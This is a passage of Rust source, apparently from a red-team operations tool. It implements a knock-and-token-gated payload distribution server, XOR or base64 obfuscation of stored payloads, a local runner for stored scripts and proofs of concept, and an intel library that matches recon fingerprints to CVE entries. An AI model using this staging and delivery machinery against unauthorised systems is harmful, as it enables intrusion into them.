            "count": count,
            "enabled": enabled,
            "scheduler": {
                "pause": pause,
                "tick_ms": self.sched_tick_ms.load(Ordering::SeqCst),
            },
            "items": items,
        }))
    }

    /// 调度器状态投影（status 聚合面消费——装载失败不炸 status，计数归零）。
    pub fn scheduler_projection(&self) -> serde_json::Value {
        let (enabled, total) = match self.load_schedules_cached() {
            Ok(l) => (l.iter().filter(|s| s.enabled).count(), l.len()),
            Err(_) => (0, 0),
        };
        serde_json::json!({
            "pause": self.sched_pause.lock().clone(),
            "enabled_schedules": enabled,
            "total_schedules": total,
            "tick_ms": self.sched_tick_ms.load(Ordering::SeqCst),
        })
    }

    /// 手动立即发车（schedule_run_now 臂）：操作员意志本身即授权（不走计
    /// 划闸；超计划动作照走逐发审批的原则不变——工具调用路径宿主管线照
    /// 过）；不占轮次标记/发车记账（手动执行与自动发车分开记账）。
    pub fn schedule_run_now(self: &Arc<Self>, sched_id: &str) -> Result<serde_json::Value, String> {
        let sched = self
            .load_schedules_cached()?
            .into_iter()
            .find(|s| s.sched_id == sched_id)
            .ok_or_else(|| format!("调度不存在: {sched_id}"))?;
        let r = self.pipe_run(
            &sched.pipe_id,
            &sched.target_ids,
            &sched.entry_ids,
            sched.entry_id.as_deref(),
            sched.cmd.as_deref(),
            sched.timeout_secs,
            &sched.vars,
            // 代班授权：手动 run_now 操作员意志本身即授权（同函数语义注释
            // ——点名发车=当场批；自动 tick 路径走计划预授权另臂）。
            true,
        )?;
        Ok(r)
    }

    // -----------------------------------------------------------------------
    // 载荷分发服务 + knocker（批次 D——supervisor 线程 + 最小 HTTP：
    // std TcpListener 零新增链路依赖；内容寻址 blob + token/knock 双闸）
    // -----------------------------------------------------------------------

    /// 分发服务状态读取（mtime 缓存——supervisor tick 高频；缺席 = None）。
    fn payload_state_cached(&self) -> Result<Option<crate::model::PayloadServerState>, String> {
        let p = self.require_data_dir()?;
        let path = p.payload_server_file();
        if !path.is_file() {
            return Ok(None);
        }
        let mt = std::fs::metadata(&path)
            .and_then(|m| m.modified())
            .map_err(|e| format!("分发服务状态 mtime 读取失败: {e}"))?;
        {
            let cache = self.payload_state_cache.lock();
            if let Some((t, s)) = cache.as_ref()
                && *t == mt
            {
                return Ok(Some(s.clone()));
            }
        }
        let s = crate::store::PayloadServerStore::load(&path)?
            .ok_or_else(|| "分发服务状态文件消失（读-写竞态）——下个周期重试".to_string())?;
        *self.payload_state_cache.lock() = Some((mt, s.clone()));
        Ok(Some(s))
    }

    /// 分发服务 supervisor tick（gouchen-payload 线程周期 + 测试同步调）：
    /// 欲态 = 状态文件 enabled 且非急停；estop 即刻解绑（状态保持，release
    /// 后下个周期复原）；bind 失败一次性注记（status/bind_err 可见，下周期
    /// 重试）；在位时 accept 泵——每连接串行处理（载荷拉取短平快，并发帽
    /// 不做，诚实边界）。
    pub fn payload_server_tick(self: &Arc<Self>) {
        let estop = self.estop.load(Ordering::SeqCst);
        let desired: Option<u16> = if estop {
            None
        } else {
            match self.payload_state_cached() {
                Ok(s) if s.as_ref().is_some_and(|s| s.enabled) => {
                    Some(s.unwrap_or_else(|| unreachable!()).port)
                }
                Ok(_) => None,
                Err(e) => {
                    let mut err = self.payload_bind_err.lock();
                    if err.as_deref() != Some(e.as_str()) {
                        *err = Some(e.clone());
                        self.startup_notes
                            .lock()
                            .push(format!("载荷分发状态读取失败: {e}"));
                    }
                    None
                }
            }
        };
        let mut guard = self.payload_listener.lock();
        let current = guard
            .as_ref()
            .and_then(|l| l.local_addr().ok())
            .map(|a| a.port());
        // 期望口 0（系统临时口）已绑定即满足——拿实际口比对 desired(0) 会
        // 永不相等，导致每 tick 拆旧监听重绑新口（客户端间歇拒绝）。
        // 「未监听且不欲监听」= 稳态：不发迁移事件（否则停服期每 tick 一条
        // payload.server/stopped——事件流被重复噪声灌满，真实迁移被淹）。
        let satisfied = match (desired, current) {
            (None, None) => true,
            (Some(want), Some(have)) => want == 0 || want == have,
            _ => false,
        };
        if !satisfied {
            match desired {
                Some(port) => {
                    *guard = None;
                    match std::net::TcpListener::bind(("0.0.0.0", port)) {
                        Ok(l) => {
                            let _ = l.set_nonblocking(true);
                            *guard = Some(l);
                            self.payload_bind_err.lock().take();
                            self.key_event(
                                crate::model::event_type::PAYLOAD_SERVER,
                                None,
                                serde_json::json!({ "action": "listening", "port": port }),
                            );
                        }
                        Err(e) => {
                            let msg = format!("bind 0.0.0.0:{port} 失败: {e}");
                            let mut err = self.payload_bind_err.lock();
                            if err.as_deref() != Some(msg.as_str()) {
                                *err = Some(msg.clone());
                                self.startup_notes
                                    .lock()
                                    .push(format!("载荷分发监听失败（下周期重试）: {msg}"));
                            }
                        }
                    }
                }
                None => {
                    *guard = None;
                    self.key_event(
                        crate::model::event_type::PAYLOAD_SERVER,
                        None,
                        serde_json::json!({ "action": if estop { "estop_unbound" } else { "stopped" } }),
                    );
                }
            }
        }
        if let Some(l) = guard.as_ref() {
            // WouldBlock = 队列空（非阻塞监听）；其他错误下周期再见。
            while let Ok((stream, peer)) = l.accept() {
                self.payload_handle_conn(stream, peer.ip());
            }
        }
    }

    /// 单连接处理（GET /k/<knock_token> 敲门 / GET /p/<sha256>?t=<token>
    /// 拉取；最小 HTTP 解析——请求头 8KB 帽；错误面统一短语不区分原因
    /// 细节：token 失败与窗口缺失同回 403，不给探测者信息差）。
    fn payload_handle_conn(&self, mut stream: std::net::TcpStream, peer: std::net::IpAddr) {
        use std::io::Read as _;
        let _ = stream.set_read_timeout(Some(std::time::Duration::from_secs(5)));
        let _ = stream.set_write_timeout(Some(std::time::Duration::from_secs(5)));
        let mut buf = Vec::with_capacity(512);
        let mut chunk = [0u8; 1024];
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        loop {
            match stream.read(&mut chunk) {
                Ok(0) => break,
                Ok(n) => {
                    buf.extend_from_slice(&chunk[..n]);
                    if buf.windows(4).any(|w| w == b"\r\n\r\n") || buf.len() > 8192 {
                        break;
                    }
                }
                // 非阻塞流（Windows 下 accept 出的 socket 继承监听口的非阻塞
                // 态）：数据未达是常态不是终态——等满读超时窗再放弃，否则
                // accept 早于数据到达一拍就把请求读成空 → 恒 405。
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    if std::time::Instant::now() >= deadline {
                        break;
                    }
                    std::thread::sleep(std::time::Duration::from_millis(5));
                }
                Err(_) => break,
            }
        }
        let head = String::from_utf8_lossy(&buf);
        let line = head.lines().next().unwrap_or("");
        let mut parts = line.split_whitespace();
        let method = parts.next().unwrap_or("");
        let target = parts.next().unwrap_or("");
        if method != "GET" {
            Self::http_respond(&mut stream, 405, "method not allowed", b"");
            return;
        }
        let (path, query) = target.split_once('?').unwrap_or((target, ""));
        let q_token = query
            .split('&')
            .find_map(|kv| kv.strip_prefix("t="))
            .unwrap_or("");
        if let Some(knock) = path.strip_prefix("/k/") {
            self.payload_handle_knock(&mut stream, peer, knock);
        } else if let Some(sha) = path.strip_prefix("/p/") {
            self.payload_handle_pull(&mut stream, peer, sha, q_token);
        } else {
            Self::http_respond(&mut stream, 404, "not found", b"");
        }
    }

    /// 敲门臂：token 常量比较命中 → 源 IP 开窗（PAYLOAD_KNOCK_WINDOW_SECS；
    /// 窗口进程内存态——重启后需重新敲门，诚实边界）。
    fn payload_handle_knock(
        &self,
        stream: &mut std::net::TcpStream,
        peer: std::net::IpAddr,
        knock: &str,
    ) {
        let ok = self
            .payload_state_cached()
            .ok()
            .flatten()
            .is_some_and(|s| s.enabled && Self::ct_eq(knock, &s.knock_token));
        if !ok {
            Self::http_respond(stream, 403, "forbidden", b"");
            return;
        }
        self.knock_windows.lock().insert(
            peer,
            now_ms() + crate::model::PAYLOAD_KNOCK_WINDOW_SECS * 1000,
        );
        self.key_event(
            crate::model::event_type::PAYLOAD_KNOCK,
            None,
            serde_json::json!({ "peer": peer.to_string() }),
        );
        Self::http_respond(stream, 200, "ok", b"knock accepted\n");
    }

    /// 拉取臂：token 常量比较 + 敲门窗口双闸（失败同 403）；sha 只放行
    /// 64 位小写十六进制（文件名即路径——拼接不可能）；命中留痕（peer +
    /// 短哈希 + 体积，不含内容）。
    fn payload_handle_pull(
        &self,
        stream: &mut std::net::TcpStream,
        peer: std::net::IpAddr,
        sha: &str,
        token: &str,
    ) {
        let state_ok = self
            .payload_state_cached()
            .ok()
            .flatten()
            .is_some_and(|s| s.enabled && Self::ct_eq(token, &s.token));
        let window_ok = self
            .knock_windows
            .lock()
            .get(&peer)
            .is_some_and(|exp| *exp > now_ms());
        let sha_ok = sha.len() == 64
            && sha
                .bytes()
                .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b));
        if !state_ok || !window_ok {
            Self::http_respond(stream, 403, "forbidden", b"");
            return;
        }
        if !sha_ok {
            Self::http_respond(stream, 404, "not found", b"");
            return;
        }
        let Ok(p) = self.require_data_dir() else {
            Self::http_respond(stream, 404, "not found", b"");
            return;
        };
        match std::fs::read(p.payload_blob_file(sha)) {
            Ok(blob) => {
                self.key_event(
                    crate::model::event_type::PAYLOAD_PULLED,
                    None,
                    serde_json::json!({
                        "peer": peer.to_string(),
                        "sha16": &sha[..16],
                        "size": blob.len(),
                    }),
                );
                Self::http_respond_bytes(stream, 200, "ok", "application/octet-stream", &blob);
            }
            Err(_) => Self::http_respond(stream, 404, "not found", b""),
        }
    }

    /// 最小 HTTP 响应（reason 短语 + Content-Length + 短 body）。
    fn http_respond(stream: &mut std::net::TcpStream, code: u16, reason: &str, body: &[u8]) {
        Self::http_respond_bytes(stream, code, reason, "text/plain; charset=utf-8", body);
    }

    fn http_respond_bytes(
        stream: &mut std::net::TcpStream,
        code: u16,
        reason: &str,
        ctype: &str,
        body: &[u8],
    ) {
        use std::io::Write as _;
        let head = format!(
            "HTTP/1.1 {code} {reason}\r\nContent-Type: {ctype}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            body.len()
        );
        let _ = stream.write_all(head.as_bytes());
        let _ = stream.write_all(body);
        let _ = std::io::Write::flush(stream);
    }

    /// token 常量时间比较（同长 XOR 折叠不短路；长度差早退会泄露长度——
    /// token 定长 40 hex，等价无泄露）。
    fn ct_eq(a: &str, b: &str) -> bool {
        let (ab, bb) = (a.as_bytes(), b.as_bytes());
        if ab.len() != bb.len() {
            return false;
        }
        let mut d = 0u8;
        for (x, y) in ab.iter().zip(bb.iter()) {
            d |= x ^ y;
        }
        d == 0
    }

    /// token 生成（时间+进程熵源经 SHA-256——非 CSPRNG：操作机场景下 40
    /// hex 字符的摘要空间不可枚举，够用且诚实；轮换 = 删状态文件重新 serve）。
    fn gen_token() -> String {
        static SEQ: AtomicU64 = AtomicU64::new(0);
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        use sha2::Digest as _;
        let digest = sha2::Sha256::digest(
            format!(
                "{}|{}|{}",
                nanos,
                std::process::id(),
                SEQ.fetch_add(1, Ordering::Relaxed)
            )
            .as_bytes(),
        );
        let hex = format!("{:x}", digest);
        hex[..crate::model::PAYLOAD_TOKEN_HEX_LEN].to_string()
    }

    /// 载荷入库（payload_add 臂）：base64 解码 → sha256 内容寻址 blob 落盘
    /// → 清单条目登记（payload_id 幂等覆盖——同 id 换内容重指向，旧 blob
    /// 无引用才删盘）。帽 1 MiB（脚本/小件库——不是固件仓库）。
    pub fn payload_add(
        &self,
        payload_id: &str,
        content_b64: &str,
        note: Option<&str>,
        obf: Option<&str>,
        obf_key: Option<&str>,
    ) -> Result<serde_json::Value, String> {
        crate::native_plugin::validate_bare_name(payload_id)
            .map_err(|e| format!("payload_id 非法: {e}"))?;
        use base64::Engine as _;
        let content = base64::engine::general_purpose::STANDARD
            .decode(content_b64.trim())
            .map_err(|e| format!("content_b64 非法 base64: {e}"))?;
        if content.is_empty() {
            return Err("载荷内容为空（解码后 0 字节）——空载荷不入库".to_string());
        }
        if content.len() > crate::model::PAYLOAD_MAX_BYTES {
            return Err(format!(
                "载荷内容超帽（≤{} 字节，现 {}）",
                crate::model::PAYLOAD_MAX_BYTES,
                content.len()
            ));
        }
        // 混淆形态归一 + 密钥闸（批次五 D）：xor 必带 key（16..=64 字符）；
        // b64/none 带 key = 诚实忽略 + 注记（不猜不静默）。
        let obf_n = match obf.map(str::trim).filter(|s| !s.is_empty()) {
            None => crate::model::payload_obf::NONE.to_string(),
            Some(o) => {
                if !crate::model::payload_obf::ALL.contains(&o) {
                    return Err(format!("obf 词表越界: {o}（允许 none|b64|xor）"));
                }
                o.to_string()
            }
        };
        let key_owned = obf_key.map(str::trim).unwrap_or("").to_string();
        let key_len = key_owned.chars().count();
        let key_bytes: Vec<u8>;
        let mut ignored_note: Option<String> = None;
        match obf_n.as_str() {
            crate::model::payload_obf::XOR => {
                if !(16..=64).contains(&key_len) {
                    return Err(format!(
                        "obf=xor 必须带 obf_key（16..=64 字符，现 {key_len}）"
                    ));
                }
                key_bytes = key_owned.as_bytes().to_vec();
            }
            _ => {
                if key_len > 0 {
                    ignored_note = Some(format!("obf_key 已给但形态为 {obf_n}——诚实忽略"));
                }
                key_bytes = Vec::new();
            }
        }
        // 入库即混淆：blob 与 sha256 都是混淆后字节（内容寻址不变式保持）。
        let stored = crate::model::obf_encode(&obf_n, &key_bytes, &content);
        use sha2::Digest as _;
        let sha = format!("{:x}", sha2::Sha256::digest(&stored));
        let p = self.require_data_dir()?;
        std::fs::create_dir_all(p.payload_blobs_dir())
            .map_err(|e| format!("blob 目录创建失败: {e}"))?;
        let mut items = crate::store::PayloadStore::load(&p.payload_manifest_file())?;
        let prev_sha = items
            .iter()
            .find(|e| e.payload_id == payload_id)
            .map(|e| e.sha256.clone());
        let orphan = match &prev_sha {
            Some(old) if *old != sha => {
                let still_ref = items
                    .iter()
                    .any(|e| e.payload_id != payload_id && e.sha256 == *old);
                if still_ref { None } else { Some(old.clone()) }
            }
            _ => None,
        };
        let note = note.map(|s| s.trim().to_string()).unwrap_or_default();
        let key_field = if obf_n == crate::model::payload_obf::XOR {
            Some(key_owned.clone())
        } else {
            None
        };
        let new_entry = crate::model::PayloadEntry {
            payload_id: payload_id.to_string(),
            sha256: sha.clone(),
            size: stored.len() as u64,
            note: note.clone(),
            obf: obf_n.clone(),
            obf_key: key_field.clone(),
            added_ms: now_ms(),
        };
        new_entry.validate()?; // 装配面同闸（清单手编校验同源——size/sha 形态由本臂保证，防未来漂移）
        match items.iter_mut().find(|e| e.payload_id == payload_id) {
            Some(e) => {
                e.sha256 = sha.clone();
                e.size = stored.len() as u64;
                e.note = note;
                e.obf = obf_n.clone();
                e.obf_key = key_field;
                e.added_ms = now_ms();
            }
            None => items.push(new_entry),
        }
        std::fs::write(p.payload_blob_file(&sha), &stored)
            .map_err(|e| format!("blob 写入失败: {e}"))?;
        crate::store::PayloadStore::save(&p.payload_manifest_file(), &items)?;
        if let Some(old_sha) = orphan {
            // 引用清零的旧 blob 回收（失败无害——内容寻址残留不碍事）。
            let _ = std::fs::remove_file(p.payload_blob_file(&old_sha));
        }
        let mut v = serde_json::json!({
            "payload_id": payload_id,
            "sha256": sha,
            "sha16": &sha[..16],
            "size": stored.len(),
            "obf": obf_n,
            "replaced": prev_sha.is_some(),
            "note": "拉取链 {payload_base}/p/<sha256>?t=<token>（敲门 {payload_base}/k/<knock_token>）；入库即混淆——blob 与 sha256 均为混淆后字节",
        });
        if let Some(n) = ignored_note {
            v["notes"] = serde_json::json!([n]);
        }
        Ok(v)
    }

    /// 载荷清单（payload_list 臂）。
    pub fn payload_list(&self) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let items = crate::store::PayloadStore::load(&p.payload_manifest_file())?;
        let listed: Vec<serde_json::Value> = items.iter().map(|e| e.project()).collect();
        Ok(serde_json::json!({ "count": listed.len(), "items": listed }))
    }

    /// 载荷移除（payload_remove 臂）：清单摘条 + 引用计数删 blob（同内容
    /// 多 id 共享时只摘条不删盘）。
    pub fn payload_remove(&self, payload_id: &str) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let mut items = crate::store::PayloadStore::load(&p.payload_manifest_file())?;
        let Some(pos) = items.iter().position(|e| e.payload_id == payload_id) else {
            return Err(format!("载荷不存在: {payload_id}"));
        };
        let sha = items.remove(pos).sha256;
        let blob_deleted = if items.iter().any(|e| e.sha256 == sha) {
            false
        } else {
            std::fs::remove_file(p.payload_blob_file(&sha)).is_ok()
        };
        crate::store::PayloadStore::save(&p.payload_manifest_file(), &items)?;
        Ok(serde_json::json!({
            "removed": true,
            "payload_id": payload_id,
            "blob_deleted": blob_deleted,
        }))
    }

    /// 分发服务开关（payload_serve 臂）：登记欲态（supervisor 下个周期接管
    /// 监听——本臂不直接 bind）；token/knock_token 首次启用生成；状态文件
    /// 持久化 → 重启恢复上次启停态。port 缺省 = 上次或默认口；0 = 系统临时
    /// 口（实际口以 payload_status 为准）。
    pub fn payload_serve(
        &self,
        enabled: bool,
        port: Option<u16>,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let mut s = self
            .payload_state_cached()?
            .unwrap_or(crate::model::PayloadServerState {
                schema_version: crate::model::PAYLOAD_SERVER_SCHEMA_VERSION,
                enabled: false,
                port: crate::model::PAYLOAD_DEFAULT_PORT,
                token: String::new(),
                knock_token: String::new(),
            });
        if let Some(port) = port {
            s.port = port;
        }
        if enabled {
            if s.token.is_empty() {
                s.token = Self::gen_token();
            }
            if s.knock_token.is_empty() {
                s.knock_token = Self::gen_token();
            }
        }
        s.enabled = enabled;
        crate::store::PayloadServerStore::save(&p.payload_server_file(), &s)?;
        *self.payload_state_cache.lock() = None;
        Ok(serde_json::json!({
            "enabled": s.enabled,
            "port": s.port,
            "token": s.token,
            "knock_token": s.knock_token,
            "note": if enabled {
                "已登记——supervisor 下个轮询周期接管监听（实际口以 payload_status 为准）"
            } else {
                "已停登——supervisor 下个轮询周期解除监听（状态保留）"
            },
        }))
    }

    /// 分发服务状态（payload_status 臂）：持久态 + supervisor 投影（实际
    /// 监听口/绑定错误）+ 开放窗口清单（帽 32 条——审计面）。
    pub fn payload_status(&self) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let s = self.payload_state_cached()?;
        let (serving, actual_port) = {
            let g = self.payload_listener.lock();
            let port = g
                .as_ref()
                .and_then(|l| l.local_addr().ok())
                .map(|a| a.port());
            (g.is_some(), port)
        };
        let blobs = crate::store::PayloadStore::load(&p.payload_manifest_file())?.len();
        let now = now_ms();
        let windows: Vec<serde_json::Value> = self
            .knock_windows
            .lock()
            .iter()
            .filter(|(_, exp)| **exp > now)
            .take(32)
            .map(|(ip, exp)| {
                serde_json::json!({ "ip": ip.to_string(), "expires_in_secs": (exp - now) / 1000 })
            })
            .collect();
        let bind_err = self.payload_bind_err.lock().clone();
        Ok(serde_json::json!({
            "enabled": s.as_ref().map(|s| s.enabled).unwrap_or(false),
            "serving": serving,
            "port": actual_port,
            "configured_port": s.as_ref().map(|s| s.port),
            "token": s.as_ref().map(|s| s.token.clone()).unwrap_or_default(),
            "knock_token": s.as_ref().map(|s| s.knock_token.clone()).unwrap_or_default(),
            "knock_window_secs": crate::model::PAYLOAD_KNOCK_WINDOW_SECS,
            "blobs": blobs,
            "windows": windows,
            "bind_err": bind_err,
        }))
    }

    // -----------------------------------------------------------------------
    // 本地脚本执行缝（批次 D6——脚本即载荷成员：操作机本地跑通 + pipe
    // script 步共用执行臂）
    // -----------------------------------------------------------------------

    /// 本地脚本执行（script_run 臂）：外部 POC/脚本接入缝——脚本先经
    /// payload_add 入库（内容寻址），本臂临时落盘 + 解释器 spawn 跑通。
    /// 诚实边界：args 空白切分（无引号语义）；操作机本地执行——宿主安全
    /// 管线在工具调用层已过闸，风险档 CRITICAL 供 UI 分档展示。
    pub fn script_run(
        &self,
        payload_id: &str,
        interp: &str,
        args: Option<&str>,
        ext: Option<&str>,
        timeout_secs: Option<u64>,
    ) -> Result<serde_json::Value, String> {
        self.script_execute(
            payload_id,
            interp,
            args,
            ext,
            timeout_secs,
            &BTreeMap::new(),
        )
    }

    /// 载荷成员本地执行核心（script_run 臂 + pipe script 步共用）：blob 落
    /// 临时文件 → 解释器 spawn（{payload_path} 占位符 = 临时路径；args 缺
    /// 占位符时尾追加）→ 超时杀 → 输出双管收集 → 临时文件清理。
    fn script_execute(
        &self,
        payload_id: &str,
        interp: &str,
        args_tmpl: Option<&str>,
        ext: Option<&str>,
        timeout_secs: Option<u64>,
        vars: &BTreeMap<String, String>,
    ) -> Result<serde_json::Value, String> {
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——脚本执行拒（release 后重试）".to_string());
        }
        if interp.trim().is_empty() {
            return Err("interp 为空——解释器必填（python/sh/cmd…）".to_string());
        }
        let ext = match ext {
            Some(e) => {
                crate::model::script_ext_valid(e)?;
                format!(".{e}")
            }
            None => ".bin".to_string(),
        };
        let p = self.require_data_dir()?;
        let manifest = crate::store::PayloadStore::load(&p.payload_manifest_file())?;
        let entry = manifest
            .iter()
            .find(|e| e.payload_id == payload_id)
            .ok_or_else(|| format!("载荷不存在: {payload_id}（payload_list 查看在场清单）"))?;
        let raw = std::fs::read(p.payload_blob_file(&entry.sha256))
            .map_err(|e| format!("载荷 blob 读取失败: {e}"))?;
        // 消费端解码（操作机端透明——xor 清单缺 key = honest Err）。
        let content = crate::model::obf_decode(
            &entry.obf,
            entry.obf_key.as_deref().map(str::as_bytes),
            &raw,
        )
        .map_err(|e| format!("载荷解码失败（{}）: {e}", entry.obf.trim()))?;
        let tmp_dir = p.payload_tmp_dir();
        std::fs::create_dir_all(&tmp_dir).map_err(|e| format!("脚本临时目录创建失败: {e}"))?;
        let tmp_file = tmp_dir.join(format!("{}_{}{ext}", &entry.sha256[..12], now_ms()));
        std::fs::write(&tmp_file, &content).map_err(|e| format!("脚本临时文件写入失败: {e}"))?;
        let tmp_disp = tmp_file.display().to_string();
        let mut v = vars.clone();
        v.insert("payload_path".to_string(), tmp_disp.clone());
        let mut argv: Vec<String> = vec![interp.trim().to_string()];
        match args_tmpl.map(str::trim).filter(|s| !s.is_empty()) {
            Some(t) => {
                let rendered = crate::model::render_placeholders(t, &v);
                let mut appended = false;
                for a in rendered.split_whitespace() {
                    argv.push(a.to_string());
                    if a == tmp_disp {
                        appended = true;
                    }
                }
                if !appended {
                    argv.push(tmp_disp.clone());
                }
            }
            None => argv.push(tmp_disp.clone()),
        }
        let started = std::time::Instant::now();
        let budget = std::time::Duration::from_secs(timeout_secs.unwrap_or(30).max(1));
        let out = Self::spawn_capture(argv, &tmp_disp, budget);
        let _ = std::fs::remove_file(&tmp_file);
        let latency = started.elapsed().as_millis() as u64;
        match out {
            Ok((code, output, truncated)) => Ok(serde_json::json!({
                "payload_id": payload_id,
                "code": code,
                "output": output,
                "output_truncated": truncated,
                "latency_ms": latency,
            })),
            Err(e) => Err(format!("{e}（latency_ms={latency}）")),
        }
    }

    /// 本地进程 spawn + 双管收集 + 超时杀（CREATE_NO_WINDOW；stdout/stderr
    /// 各起读线程防管道堵死；超时 kill + 等待回收；输出截帽）。
    fn spawn_capture(
        argv: Vec<String>,
        tag: &str,
        budget: std::time::Duration,
    ) -> Result<(Option<i32>, String, bool), String> {
        use std::io::Read as _;
        use std::process::{Command, Stdio};
        let mut cmd = Command::new(&argv[0]);
        cmd.args(&argv[1..])
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .stdin(Stdio::null());
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt as _;
            cmd.creation_flags(0x0800_0000); // CREATE_NO_WINDOW
        }
        let mut child = cmd
            .spawn()
            .map_err(|e| format!("解释器 spawn 失败（{tag}）: {e}"))?;
        let mut stdout = child.stdout.take().ok_or("stdout 管道不可用")?;
        let mut stderr = child.stderr.take().ok_or("stderr 管道不可用")?;
        let so = std::thread::spawn(move || {
            let mut buf = Vec::new();
            let _ = stdout.read_to_end(&mut buf);
            buf
        });
        let se = std::thread::spawn(move || {
            let mut buf = Vec::new();
            let _ = stderr.read_to_end(&mut buf);
            buf
        });
        let deadline = std::time::Instant::now() + budget;
        let status = loop {
            match child.try_wait() {
                Ok(Some(st)) => break Ok(st),
                Ok(None) if std::time::Instant::now() >= deadline => {
                    let _ = child.kill();
                    let _ = child.wait();
                    break Err(format!("脚本执行超时（>{budget:?}）——已强杀"));
                }
                Ok(None) => std::thread::sleep(std::time::Duration::from_millis(20)),
                Err(e) => {
                    let _ = child.kill();
                    let _ = child.wait();
                    break Err(format!("进程等待失败: {e}"));
                }
            }
        };
        let mut so_buf = so.join().unwrap_or_default();
        let se_buf = se.join().unwrap_or_default();
        so_buf.extend_from_slice(&se_buf);
        let mut truncated = false;
        if so_buf.len() > ACTION_STEP_OUTPUT_CAP {
            truncated = true;
        }
        let text: String = String::from_utf8_lossy(&so_buf)
            .chars()
            .take(ACTION_STEP_OUTPUT_CAP)
            .collect();
        match status {
            Ok(st) => Ok((st.code(), text, truncated)),
            Err(e) => Err(e),
        }
    }

    // -----------------------------------------------------------------------
    // 情报库（批次 D7——「指纹→打法」机械主干：intel.json 数据文件语义 +
    // recon/probe 指纹集交集匹配；AI 选型接入点批次五）
    // -----------------------------------------------------------------------

    /// 情报库装载（mtime 缓存 + 装载期逐条校验——手编热重载与 intel_add
    /// 同校验；坏条目诚实拒不缓存坏表，修好即自愈）。
    fn load_intel_cached(&self) -> Result<Vec<crate::model::IntelEntry>, String> {
        let cfg = self.require_config_dir()?;
        let path = crate::store::IntelStore::path(cfg);
        if !path.is_file() {
            return Ok(Vec::new());
        }
        let mt = std::fs::metadata(&path)
            .and_then(|m| m.modified())
            .map_err(|e| format!("情报库 mtime 读取失败: {e}"))?;
        {
            let cache = self.intel_cache.lock();
            if let Some((t, list)) = cache.as_ref()
                && *t == mt
            {
                return Ok(list.clone());
            }
        }
        let list = crate::store::IntelStore::load(cfg)?;
        for e in &list {
            e.validate()
                .map_err(|err| format!("情报库条目非法: {err}（需人工修复）"))?;
        }
        *self.intel_cache.lock() = Some((mt, list.clone()));
        Ok(list)
    }

    fn save_intel(&self, items: &[crate::model::IntelEntry]) -> Result<(), String> {
        let cfg = self.require_config_dir()?;
        crate::store::IntelStore::save(cfg, items)?;
        *self.intel_cache.lock() = None;
        Ok(())
    }

    /// 情报条目入库（intel_add 臂——幂等覆盖同 id；首登 added_ms 保留）。
    pub fn intel_add(
        &self,
        mut entry: crate::model::IntelEntry,
    ) -> Result<serde_json::Value, String> {
        entry.validate()?;
        let mut items = self.load_intel_cached()?;
        let mut replaced = false;
        if let Some(old) = items.iter_mut().find(|e| e.intel_id == entry.intel_id) {
            entry.added_ms = old.added_ms;
            *old = entry.clone();
            replaced = true;
        } else {
            entry.added_ms = now_ms();
            items.push(entry.clone());
        }
        self.save_intel(&items)?;
        Ok(serde_json::json!({
            "added": true,
            "replaced": replaced,
            "entry": entry.project(),
        }))
    }

    /// 情报条目移除（intel_remove 臂）。
    pub fn intel_remove(&self, intel_id: &str) -> Result<serde_json::Value, String> {
        let mut items = self.load_intel_cached()?;
        let before = items.len();
        items.retain(|e| e.intel_id != intel_id);
        if items.len() == before {
            return Err(format!("情报条目不存在: {intel_id}"));
        }
        self.save_intel(&items)?;
        Ok(serde_json::json!({ "removed": true, "intel_id": intel_id }))
    }

    /// 情报清单（intel_list 臂）。
    pub fn intel_list(&self) -> Result<serde_json::Value, String> {
        let items = self.load_intel_cached()?;
        let listed: Vec<serde_json::Value> = items.iter().map(|e| e.project()).collect();
        Ok(serde_json::json!({ "count": listed.len(), "items": listed }))
    }

    /// 情报检索（intel_search 臂）：子串大小写不敏感扫 title/cve/note/
    /// poc_ref/fingerprints。
    pub fn intel_search(&self, query: &str) -> Result<serde_json::Value, String> {
        let q = query.trim().to_lowercase();
        if q.is_empty() {
            return Err("query 为空——检索子串必填".to_string());
        }
        let items = self.load_intel_cached()?;
        let hit: Vec<serde_json::Value> = items
            .iter()
            .filter(|e| {
                e.title.to_lowercase().contains(&q)
                    || e.cve.to_lowercase().contains(&q)
                    || e.note.to_lowercase().contains(&q)
                    || e.poc_ref.to_lowercase().contains(&q)
                    || e.fingerprints.iter().any(|f| f.to_lowercase().contains(&q))
            })
            .map(|e| e.project())
            .collect();
        Ok(serde_json::json!({ "count": hit.len(), "query": query, "items": hit }))
    }

    /// 指纹匹配（intel_match 臂）：输入指纹集 × 条目匹配键双向子串交集
    ///（大小写不敏感——Web 根指纹粗粒度可用）→ 候选按命中数降序。
    pub fn intel_match(&self, fingerprints: &[String]) -> Result<serde_json::Value, String> {
        if fingerprints.is_empty() {
            return Err("fingerprints 为空——recon/probe 指纹清单必填".to_string());
        }
        let inputs: Vec<String> = fingerprints
            .iter()
            .map(|f| f.trim().to_lowercase())
            .filter(|f| !f.is_empty())
            .collect();
        if inputs.is_empty() {
            return Err("fingerprints 全空白——recon/probe 指纹清单必填".to_string());
        }
        let items = self.load_intel_cached()?;
        let mut cands: Vec<(usize, serde_json::Value)> = items
            .iter()
            .filter_map(|e| {
                let mut matched = Vec::new();
                for f in &e.fingerprints {
                    let fl = f.to_lowercase();
                    if inputs.iter().any(|i| i.contains(&fl) || fl.contains(i)) {
                        matched.push(f.clone());
                    }
                }
                if matched.is_empty() {
                    None
                } else {
                    Some((
                        matched.len(),
                        serde_json::json!({
                            "entry": e.project(),
                            "hits": matched.len(),
                            "matched": matched,
                        }),
                    ))
                }
            })
            .collect();
        cands.sort_by_key(|c| std::cmp::Reverse(c.0));
        let listed: Vec<serde_json::Value> = cands.into_iter().map(|(_, v)| v).collect();
        Ok(serde_json::json!({ "count": listed.len(), "items": listed }))
    }

    /// 缴获入库（capture_add 臂）：base64 内容解码落语料旁车文件 + 元数据；
